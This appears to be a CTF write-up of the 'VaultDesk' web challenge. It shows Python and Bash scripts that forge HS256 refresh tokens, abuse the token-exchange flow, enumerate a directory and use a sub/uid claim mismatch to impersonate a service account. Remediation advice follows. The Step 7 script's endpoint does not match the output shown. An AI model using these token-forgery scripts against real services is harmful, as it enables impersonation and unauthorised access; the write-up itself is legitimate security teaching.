---
title: "ESIG Tech Arena CTF 2026: VaultDesk"
description: "JWT trust confusion between microservices across the sub and uid claims."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | ESIG Tech Arena CTF 2026 |
| **Category** | Web |
| **Team** | Chibrax2000 |
| **Target** | `https://vaultdesk.ctf.esig.tg/` |
| **Flag** | `EthACTF{kid_bound_hmac_meets_uid_trust_split}` |
| **Solved By** | **Fendi** |

---

## 1. Context and objective

VaultDesk is built on a microservice architecture separating three major components:

- Auth Service
- API Gateway
- Reporting Engine

The objective is to reach the executive briefing on the restricted endpoint `/api/reporting/briefings/internal` starting from a standard user account (`role: user`).

## 2. Vulnerability analysis (root cause)

The flaw comes from a broken trust between services (JWT Trust Confusion):

- The API Gateway and the Auth Service use the `sub` claim to identify the authenticated user.
- The Reporting Engine relies on the `uid` claim to resolve the identity and grant authorizations (`role: manager`, `clearance: l2`), without checking whether `uid` actually matches the authenticated subject in `sub`.

By exploiting the Token Exchange mechanism with an HMAC signature (`HS256`) tied to the API client key (`kid`), a user can forge tokens to impersonate a privileged service account.

## 3. Step-by-step walkthrough

### Step 1 - Authentication and JWT inspection

1. Create an account on the platform [https://vaultdesk.ctf.esig.tg/](https://vaultdesk.ctf.esig.tg/) then log in.
2. Retrieve the `accessToken` in DevTools > Application > Local Storage.

Analysis of the initial user token payload:

- `sub`: user identifier
- `role`: user
- `scope`: reports.basic
- `aud`: vaultdesk-api
- Algorithm: RS256

![The decoded user token](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/7e918dbf-541e-4399-b7b4-2f864352c2b0.png)
{: .shadow .rounded-10 }

![The token in local storage](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_134047.png)
{: .shadow .rounded-10 }

*Screenshot 1: base user token extracted from Local Storage (RS256, role: user, aud: vaultdesk-api).*

### Step 2 - Identifying the target endpoint

The Reports page gives the access path to the restricted briefing:

- Endpoint: `GET /api/reporting/briefings/internal`
- Required: `scope = reports.internal`, `audience = vaultdesk-reporting`

The base user token is rejected by the service because of an insufficient audience and scope.

JSON

```
HTTP/1.1 403 Forbidden
{
  "error": "Invalid audience or scope",
  "required_scope": "reports.internal",
  "required_audience": "vaultdesk-reporting"
}
```

![The Reporting Engine rejecting the base token](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_134304.png)
{: .shadow .rounded-10 }

*Screenshot 2 shows the request being rejected by the Reporting Engine because of invalid aud and scope claims.*

### Step 3 - Studying the developer documentation

The Developer page (Handbook) details how the authentication API works:

- `POST /api/auth/refresh`
- `POST /api/auth/token`
- Grant type: `urn:ietf:params:oauth:grant-type:token-exchange`
- Claims required for reporting: `uid`, `clearance: l2`, `aud: vaultdesk-reporting`

![The developer handbook, part 1](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_134458.png)
{: .shadow .rounded-10 }

![The developer handbook, part 2](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_32.png)
{: .shadow .rounded-10 }

*Screenshot 3 documents the Developer page, spelling out the refresh endpoints and the clearance claims.*

### Step 4 - Registering a machine client

In the Developer tab, create an API client:

1. Generate the client and keep the `client_id` and the `client_secret`.
2. The `client_secret` is shown only once.
3. The `client_id` will serve as the `kid` reference in the JWT header (`kid: CLIENT_ID`).

![The registered machine client](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_33.png)
{: .shadow .rounded-10 }

*Screenshot 4 confirms the creation of the machine client with its client_id and secret.*

### Step 5 - Forging the refresh token (HS256)

To guarantee the accuracy of the HMAC-SHA256 signature and to automate the generation of the timestamps (`iat` and `exp`), we use a dedicated Python script instead of a web GUI.

The script takes the `client_id` (serving as `kid` in the header), the `client_secret` as the signing key, and sets the required scopes (`token.exchange`, `reports.internal`, `directory.read`).

Create a `forge.py` file:

Python

```python
import jwt
import time

client_id = "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
client_secret = "REDACTED"

headers = {
    "alg": "HS256",
    "typ": "refresh",
    "kid": client_id
}

payload = {
    "sub": "utilisateur9",
    "scope": "token.exchange reports.internal directory.read",
    "typ": "refresh",
    "aud": "vaultdesk-refresh",
    "iss": "https://auth.vaultdesk.local",
    "iat": int(time.time()),
    "exp": int(time.time()) + 3600
}

token = jwt.encode(payload, client_secret, algorithm="HS256", headers=headers)
print("Refresh Token Forge :")
print(token)
```

Run the script in your terminal:

Bash

```
python3 forge.py
```

![Local generation of the HS256 refresh token](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_135912.png)
{: .shadow .rounded-10 }

*Screenshot 5 shows the local generation of the Refresh Token signed in HS256 with the client secret key.*

And if you would rather use a GUI:

1. Go to [jwt.io](https://jwt.io/).
2. Change the algorithm to **HS256**.
3. In **HEADER**, paste:

JSON

```
{
  "alg": "HS256",
  "typ": "refresh",
  "kid": "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
}
```

1. In **PAYLOAD**, paste:

JSON

```
{
  "sub": "utilisateur9",
  "scope": "token.exchange reports.internal directory.read",
  "typ": "refresh",
  "aud": "vaultdesk-refresh",
  "iss": "https://auth.vaultdesk.local",
  "iat": 1710000000,
  "exp": 1710003600
}
```

![Editing the token in jwt.io](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_34.png)
{: .shadow .rounded-10 }

In **VERIFY SIGNATURE**, tick *secret base64 encoded* (if needed) and paste your secret.

### Step 6 - Running the refresh and token exchange

1. Send the forged Refresh Token to the refresh endpoint through a POST request:

Bash

```
curl -X POST https://vaultdesk.ctf.esig.tg/api/auth/refresh \
  -H "Content-Type: application/json" \
  -d '{"refresh_token": "<FORGED_REFRESH_TOKEN>"}'
```

1. Exchange the obtained token for a target token:

Bash

```
curl -X POST https://vaultdesk.ctf.esig.tg/api/auth/token \
  -H "Authorization: Bearer <NEW_ACCESS_TOKEN>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:token-exchange" \
  -d "subject_token=<NEW_ACCESS_TOKEN>" \
  -d "audience=vaultdesk-reporting"
```

To exploit the JWT Trust Confusion vulnerability on the VaultDesk application, I automated the generation of the forged refresh token by injecting the `client_id` into the `kid` header and tying it to the real technical `sub` of our user (`e7375513-309e-496c-89a4-a77d9d314188`).

The Python script below carries out the two critical actions:

1. It forges and sends the Refresh Token to the `/api/auth/refresh` endpoint to obtain a valid `access_token`.
2. It reuses that `access_token` to perform a Token Exchange toward the reporting audience (`vaultdesk-reporting`).

#### Full automation script (`forge.py`):

Python

```python
import requests
import jwt
import time

real_vd_refresh = "eyJ...REDACTED...REDACTED"

decoded_payload = jwt.decode(real_vd_refresh, options={"verify_signature": False})
my_real_sub = decoded_payload.get("sub")

print(f"[*] Sub extrait avec succès : {my_real_sub}")

client_id = "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
client_secret = "REDACTED"

headers = {"alg": "HS256", "typ": "refresh", "kid": client_id}
payload = {
    "sub": my_real_sub,
    "scope": "token.exchange reports.internal directory.read",
    "typ": "refresh",
    "aud": "vaultdesk-refresh",
    "iss": "https://auth.vaultdesk.local",
    "iat": int(time.time()),
    "exp": int(time.time()) + 3600
}

refresh_token = jwt.encode(payload, client_secret, algorithm="HS256", headers=headers)
if isinstance(refresh_token, bytes):
    refresh_token = refresh_token.decode('utf-8')

r1 = requests.post("https://vaultdesk.ctf.esig.tg/api/auth/refresh", json={"refresh_token": refresh_token})
print("\n--- RESPONSE REFRESH ---")
print("Status:", r1.status_code)
print("Body:", r1.text)

if r1.status_code == 200:
    access_token = r1.json().get("access_token")

    token_url = "https://vaultdesk.ctf.esig.tg/api/auth/token"

    headers_auth = {
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json"
    }

    json_data = {
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "subject_token": access_token,
        "audience": "vaultdesk-reporting"
    }

    r2 = requests.post(token_url, json=json_data, headers=headers_auth)
    print("\n--- RESPONSE TOKEN EXCHANGE ---")
    print("Status:", r2.status_code)
    print("Body:", r2.text)
```

#### Execution result (`Screenshot 6`)

![The token exchange response](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_35.png)
{: .shadow .rounded-10 }

*The JSON response confirming the generation of the access_token during the token exchange phase.*

### Step 7 - Querying the directory

Using the `/api/directory` endpoint with the `directory.read` scope lets us identify a privileged account:

Bash

```bash
#!/bin/bash

TARGET_URL="https://vaultdesk.ctf.esig.tg"
CLIENT_ID="37ad5c26-e8b4-4f73-a971-097ec462a7ea"
CLIENT_SECRET="REDACTED"

SVC_SUB="7c9e6679-7425-40de-944b-e07fc1f90ae7"

echo "[*] Étape 1 : Génération du JWT forgé pour le compte svc-reporter..."

HEADER=$(echo -n '{"alg":"HS256","typ":"refresh","kid":"'$CLIENT_ID'"}' | base64 | tr -d '=' | tr '+' '-' | tr '/' '_')

NOW=$(date +%s)
EXP=$((NOW + 3600))
PAYLOAD=$(echo -n '{"sub":"'$SVC_SUB'","scope":"token.exchange reports.internal directory.read","typ":"refresh","aud":"vaultdesk-refresh","iss":"https://auth.vaultdesk.local","iat":'$NOW',"exp":'$EXP'}' | base64 | tr -d '=' | tr '+' '-' | tr '/' '_')

SIGNATURE=$(echo -n "$HEADER.$PAYLOAD" | openssl dgst -sha256 -hmac "$(echo -n "$CLIENT_SECRET" | xxd -r -p)" -binary | base64 | tr -d '=' | tr '+' '-' | tr '/' '_')

FORGED_REFRESH_TOKEN="$HEADER.$PAYLOAD.$SIGNATURE"
echo "[+] Refresh Token forgé avec succès !"

echo -n "[*] Étape 2 : Envoi de la requête de Refresh..."
REFRESH_RESPONSE=$(curl -s -X POST "$TARGET_URL/api/auth/refresh" \
  -H "Content-Type: application/json" \
  -d "{\"refresh_token\": \"$FORGED_REFRESH_TOKEN\"}")

ACCESS_TOKEN=$(echo "$REFRESH_RESPONSE" | jq -r '.access_token')

if [ "$ACCESS_TOKEN" == "null" ] || [ -z "$ACCESS_TOKEN" ]; then
    echo " [-] Erreur lors du Refresh :"
    echo "$REFRESH_RESPONSE"
    exit 1
fi
echo " [SUCCÈS]"

echo -n "[*] Étape 3 : Interrogation des rapports internes avec le jeton..."
REPORTS_RESPONSE=$(curl -s -X GET "$TARGET_URL/api/reports/internal" \
  -H "Authorization: Bearer $ACCESS_TOKEN")

echo " [TERMINÉ]"
echo -e "\n--- RÉSULTAT DES RAPPORTS INTERNES (FLAG) ---"
echo "$REPORTS_RESPONSE" | jq .
```

- Make the script executable:

    ```bash
    chmod +x exploit.sh
    ```

- Run it:

    ```powershell
    ./exploit.sh
    ```

Response obtained:

JSON

```json
{
  "workspace": "vaultdesk-prod",
  "identities": [
    {
      "id": "7c9e6679-7425-40de-944b-e07fc1f90ae7",
      "username": "svc-reporter",
      "displayName": "Reporting Automation",
      "role": "manager",
      accountType: "service",
      "notes": "The reporting engine still resolves subject via the uid claim for automation jobs."
    },
    {
      "id": "3fa85f64-5717-4562-b3fc-2c963f66afa6",
      "username": "mchen",
      "displayName": "Maya Chen",
      "role": "analyst",
      "accountType": "human",
      "notes": "Human analyst accounts are not used by the reporting engine."
    }
  ]
}
```

![The directory enumeration, part 1](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_150924.png)
{: .shadow .rounded-10 }

![The directory enumeration, part 2](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_36.png)
{: .shadow .rounded-10 }

*Directory enumeration revealing the identifier and the manager role of svc-reporter.*

### Step 8 - Exploiting the UID / SUB confusion

A new Refresh Token is forged by combining:

- `sub`: our user's identifier (valid for the API Gateway)
- `uid`: `7c9e6679-7425-40de-944b-e07fc1f90ae7` (the `svc-reporter` account read by the Reporting Engine)
- `clearance`: `l2`

We create a Python file:

```powershell
nano exploit_final.py
```

Then the Python code with the `svc-reporter` account, refresh, and retrieval of the report/flag:

Python

```python
import requests
import jwt
import time

TARGET_URL = "https://vaultdesk.ctf.esig.tg"
CLIENT_ID = "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
CLIENT_SECRET = "REDACTED"
USER_SUB = "e7375513-309e-496c-89a4-a77d9d314188"
SVC_REPORTER_SUB = "7c9e6679-7425-40de-944b-e07fc1f90ae7"

print("[*] Étape 1 : Génération du JWT forgé (Refresh Token)...")

headers = {
    "alg": "HS256",
    "typ": "refresh",
    "kid": CLIENT_ID
}

now = int(time.time())
payload = {
    "sub": USER_SUB,
    "uid": SVC_REPORTER_SUB,
    "clearance": "l2",  # <-- On injecte le niveau d'habilitation requis !
    "scope": "token.exchange reports.internal directory.read",
    "typ": "refresh",
    "aud": "vaultdesk-refresh",
    "iss": "https://auth.vaultdesk.local",
    "iat": now,
    "exp": now + 3600
}
# Encodage JWT avec le secret client
forged_refresh_token = jwt.encode(payload, CLIENT_SECRET, algorithm="HS256", headers=headers)
if isinstance(forged_refresh_token, bytes):
    forged_refresh_token = forged_refresh_token.decode('utf-8')
print("[+] Refresh Token forgé avec succès !")

print("[*] Étape 2 : Envoi de la requête de Refresh...")
r1 = requests.post(f"{TARGET_URL}/api/auth/refresh", json={"refresh_token": forged_refresh_token})

if r1.status_code != 200:
    print(f" [-] Erreur lors du Refresh (Status {r1.status_code}) :")
    print(r1.text)
    exit(1)

initial_access_token = r1.json().get("access_token")
print(" [SUCCÈS]")

print("[*] Étape 3 : Échange de jeton (Token Exchange vers vaultdesk-reporting avec paramètres complets)...")
exchange_headers = {
    "Authorization": f"Bearer {initial_access_token}",
    "Content-Type": "application/json"
}
exchange_data = {
    "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
    "subject_token": initial_access_token,
    "audience": "vaultdesk-reporting",
    "requested_subject": SVC_REPORTER_SUB,
    "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
    "scope": "reports.internal directory.read"
}

r2 = requests.post(f"{TARGET_URL}/api/auth/token", json=exchange_data, headers=exchange_headers)

if r2.status_code != 200:
    print(f" [-] Erreur lors du Token Exchange (Status {r2.status_code}) :")
    print(r2.text)
    exit(1)

reporting_token = r2.json().get("access_token")
print(" [SUCCÈS]")

print("[*] Étape 4 : Interrogation du briefing interne avec le token RS256 échangé...")
final_headers = {"Authorization": f"Bearer {reporting_token}"}
r_final = requests.get(f"{TARGET_URL}/api/reporting/briefings/internal", headers=final_headers)

print(" [TERMINÉ]")
print("\n--- RÉSULTAT FINAL (FLAG) ---")
print(f"Status: {r_final.status_code}")
print(r_final.text)

```

Save this code in an `exploit_final.py` file and run it in your terminal:

Bash

```
python3 exploit_final.py
```

![The final exploit output, part 1](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_155156.png)
{: .shadow .rounded-10 }

![The final exploit output, part 2](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/bd90ab87-b2e3-4a1d-95bc-6865056149f2.png)
{: .shadow .rounded-10 }

#### *Successful retrieval of the executive briefing and display of the final flag.*

`EthACTF{kid_bound_hmac_meets_uid_trust_split}`

## 4. Remediation recommendations

1. **Single identity:** use the standard `sub` claim exclusively across all microservices to resolve the user's identity.
2. **Consistency check:** if a specific claim like `uid` is required, make sure it matches the value of `sub` exactly.
3. **Role immutability:** forbid the client from injecting privileges or clearances into refresh and token-exchange requests.
4. **Strict cross-service validation:** enforce a check of the `iss`, `aud`, `typ`, `exp`, `scope`, `kid` parameters and of the signature on every component of the architecture.

## Conclusion

**Challenge successfully solved by Fendi.**

Thanks for reading!

---

*Challenge solved by **Fendi***
